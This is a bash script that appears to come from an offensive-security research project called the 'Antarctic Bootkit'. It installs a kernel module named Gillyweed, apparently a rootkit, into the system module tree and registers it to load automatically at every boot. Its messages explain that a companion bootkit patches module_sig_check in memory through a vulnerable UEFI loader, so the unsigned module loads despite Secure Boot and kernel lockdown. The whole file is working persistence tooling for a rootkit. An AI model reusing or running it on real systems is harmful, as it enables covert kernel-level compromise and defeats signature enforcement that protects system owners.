#!/usr/bin/env bash



# --------------------------------------------------------------------------------------------------------------------------------------------
# Antarctic Bootkit - LKM Persistence Script
# --------------------------------------------------------------------------------------------------------------------------------------------
# Author:       TheMalwareGuardian
# Description:  Installs a kernel module and configures it to load automatically at boot time via systemd-modules-load or /etc/modules-load.d/. The module will be active on the next reboot, after the bootkit deployment script has already patched module_sig_check in-memory.
#
# Usage:        sudo ./Register_Kernel_Module.sh
# --------------------------------------------------------------------------------------------------------------------------------------------



set -euo pipefail



# --------------------------------------------------------------------------------------------------------------------------------------------
# CONFIGURATION
# --------------------------------------------------------------------------------------------------------------------------------------------

# Path to the compiled kernel module binary
MODULE_FILE="/home/themalwareguardian/Malware/Payloads/Kernel/GillyweedRootkit/GillyweedDepth02_LoadableKernelModule/LKM/Gillyweed.ko"

# Name of the module without .ko extension (used for modprobe and config files)
MODULE_NAME="gillyweed"

# Installation directory for out-of-tree kernel modules
MODULE_INSTALL_DIR="/lib/modules/$(uname -r)/extra"

# systemd-modules-load drop-in directory
MODULES_LOAD_DIR="/etc/modules-load.d"

# Config filename for the module
MODULE_CONF_FILE="${MODULES_LOAD_DIR}/${MODULE_NAME}.conf"



# --------------------------------------------------------------------------------------------------------------------------------------------
# COLORS
# --------------------------------------------------------------------------------------------------------------------------------------------

RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
BLUE='\033[0;34m'
NC='\033[0m'



# --------------------------------------------------------------------------------------------------------------------------------------------
# LOGGING
# --------------------------------------------------------------------------------------------------------------------------------------------

log_info()    { printf "${GREEN}[INFO]${NC}  %s\n" "$1"; }
log_warn()    { printf "${YELLOW}[WARN]${NC}  %s\n" "$1"; }
log_error()   { printf "${RED}[FAIL]${NC}  %s\n" "$1"; }
log_section() { printf "\n${BLUE}[----]${NC}  %s\n\n" "$1"; }



# --------------------------------------------------------------------------------------------------------------------------------------------
# CHECK ROOT
# --------------------------------------------------------------------------------------------------------------------------------------------

log_section "Checking privileges"

if [[ $EUID -ne 0 ]]; then
	log_error "This script must be run as root."
	exit 1
fi

log_info "Running as root"



# --------------------------------------------------------------------------------------------------------------------------------------------
# CHECK INPUT FILE
# --------------------------------------------------------------------------------------------------------------------------------------------

log_section "Checking input"

if [[ ! -f "$MODULE_FILE" ]]; then
	log_error "Module file not found: $MODULE_FILE"
	exit 1
fi

log_info "Module file: $MODULE_FILE"
log_info "Module name: $MODULE_NAME"
log_info "Kernel:      $(uname -r)"



# --------------------------------------------------------------------------------------------------------------------------------------------
# CHECK SECURE BOOT AND LOCKDOWN
# --------------------------------------------------------------------------------------------------------------------------------------------

log_section "Checking Secure Boot and Kernel Lockdown"

SB_STATUS=$(mokutil --sb-state 2>/dev/null || echo "unknown")

if echo "$SB_STATUS" | grep -qi "enabled"; then
    log_warn "Secure Boot is ENABLED"
    log_warn "This script registers the module for boot-time autoload, run the second script afterwards to deploy the Antarctic bootkit. On the next reboot, Antarctic will patch module_sig_check in-memory before the kernel loads the module, allowing it to load without a valid signature."
else
    log_info "Secure Boot is DISABLED or not enforced"
fi

LOCKDOWN_PATH="/sys/kernel/security/lockdown"

if [[ -f "$LOCKDOWN_PATH" ]]; then
    LOCKDOWN_STATUS=$(cat "$LOCKDOWN_PATH")
    log_warn "Kernel Lockdown is active ($LOCKDOWN_STATUS)"
    log_warn "Antarctic will patch module_sig_check at the next boot to bypass this."
else
    log_info "Kernel Lockdown not active"
fi



# --------------------------------------------------------------------------------------------------------------------------------------------
# INSTALL MODULE INTO KERNEL MODULE TREE
# --------------------------------------------------------------------------------------------------------------------------------------------

log_section "Installing module into kernel module tree"

# Create the target directory if it does not exist
mkdir -p "$MODULE_INSTALL_DIR"
log_info "Target directory $MODULE_INSTALL_DIR"

# Copy the module binary
cp "$MODULE_FILE" "$MODULE_INSTALL_DIR/${MODULE_NAME}.ko"
log_info "Module copied to $MODULE_INSTALL_DIR/${MODULE_NAME}.ko"

# Update the module dependency database so modprobe can find the module depmod scans the kernel module tree and regenerates modules.dep and related files
log_info "Running depmod to update module dependency database..."
depmod -a
log_info "depmod completed"



# --------------------------------------------------------------------------------------------------------------------------------------------
# CONFIGURE AUTOMATIC LOAD AT BOOT
# --------------------------------------------------------------------------------------------------------------------------------------------

log_section "Configuring automatic load at boot"

# systemd-modules-load reads *.conf files from /etc/modules-load.d/ at boot and loads each listed module name via modprobe before userspace starts.

if [[ -f "$MODULE_CONF_FILE" ]]; then
	log_warn "Config file already exists $MODULE_CONF_FILE, overwriting"
fi

cat > "$MODULE_CONF_FILE" <<EOF
# Antarctic Bootkit - LKM Persistence
# Module loaded at boot by systemd-modules-load.service
${MODULE_NAME}
EOF

log_info "Created $MODULE_CONF_FILE"

# Also append to /etc/modules as a fallback for non-systemd init systems
if ! grep -qx "$MODULE_NAME" /etc/modules 2>/dev/null; then
	echo "$MODULE_NAME" >> /etc/modules
	log_info "Appended to: /etc/modules"
else
	log_info "Already present in /etc/modules, skipping"
fi



# --------------------------------------------------------------------------------------------------------------------------------------------
# VERIFY MODULE IS LOADABLE RIGHT NOW
# --------------------------------------------------------------------------------------------------------------------------------------------

log_section "Verifying module is loadable in the current boot"

# Attempt to load the module immediately to confirm it works before relying on boot-time autoload. If module_sig_check has already been patched this boot, an unsigned module will load cleanly.
if modprobe "$MODULE_NAME" 2>/dev/null; then
	log_info "Module loaded successfully in current session"

	# Check it is visible in lsmod
	if lsmod | grep -q "^${MODULE_NAME}"; then
		log_info "Module visible in lsmod"
	else
		log_warn "modprobe succeeded but module not visible in lsmod"
	fi
else
	log_warn "modprobe failed in the current session"
	log_warn "This is expected if module_sig_check has not been patched yet"
	log_warn "The module will be loaded automatically on the next boot after the Antarctic bootkit has patched the kernel in-memory"
fi



# --------------------------------------------------------------------------------------------------------------------------------------------
# SUMMARY
# --------------------------------------------------------------------------------------------------------------------------------------------

log_section "Persistence configured"

log_info "Module installed:    $MODULE_INSTALL_DIR/${MODULE_NAME}.ko"
log_info "Boot config:         $MODULE_CONF_FILE"
log_info "Fallback config:     /etc/modules"
log_info ""
log_info "Boot sequence on next reboot:"
log_info "  1. UEFI firmware executes loader.efi (vulnerable app)"
log_info "  2. Antarctic bootkit runs, patches module_sig_check in vmlinux"
log_info "  3. Linux boots, systemd-modules-load loads ${MODULE_NAME}"
log_info "  4. Module is active without signature verification"
log_info ""
log_info "To verify after reboot:"
log_info "  lsmod | grep ${MODULE_NAME}"
log_info "  dmesg | grep ${MODULE_NAME}"



# sudo mkdir -p /mnt/esp
# ssudo mount /dev/sda1 /mnt/esp
# scd /mnt/esp/EFI/ubuntu

# mokutil --sb-state
# cat /sys/kernel/security/lockdown

# --------------------------------------------------------------------------------------------------------------------------------------------
# --------------------------------------------------------------------------------------------------------------------------------------------
